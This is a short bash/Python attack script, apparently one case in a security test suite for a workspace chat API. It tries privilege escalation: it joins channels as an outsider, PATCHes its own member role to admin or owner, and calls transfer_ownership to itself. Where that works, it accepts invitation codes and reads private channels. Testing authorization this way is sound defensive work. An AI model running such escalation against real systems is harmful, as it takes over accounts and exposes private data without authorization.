#!/usr/bin/env bash
# ATTACK: become a workspace member the legal way, then promote ourselves.
# RULE:   role changes are owner-or-admin; ownership moves only through transfer_ownership by the
#         owner; creating private channels and listing invitations need admin or owner.
# WHY IT MAY WORK: a handler that checks "is the caller a member" instead of "is the caller an
#         admin" lets a new member edit the member list, including their own row.
# HOW:    join a public channel of each open workspace (allowed), then PATCH our own role to
#         admin/owner and try transfer_ownership to ourselves; afterwards read whatever the new
#         role opens (invitation codes, private channels, groups).
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
scout(t)
uid = me.get("id")
for cid in channel_ids():
    if not alive(): break
    post(f"/api/channels/{cid}/join", t)
get("/api/workspaces", t)
up = False
for s in sorted(KNOWN["slugs"]):
    if not alive(): break
    for role in ("admin", "owner"):
        if 200 <= http("PATCH", f"/api/workspaces/{s}/members/{uid}", t, {"role": role}).status < 300:
            up = True
    if 200 <= post(f"/api/workspaces/{s}/transfer_ownership", t, {"new_owner_id": uid}).status < 300:
        up = True
if up:
    read_all_as(t)
    for code in sorted(KNOWN["codes"]):
        post(f"/api/invitations/{code}/accept", t)
    for cid in channel_ids():
        if not alive(): break
        post(f"/api/channels/{cid}/join", t)
        read_channel(cid, t)
PY
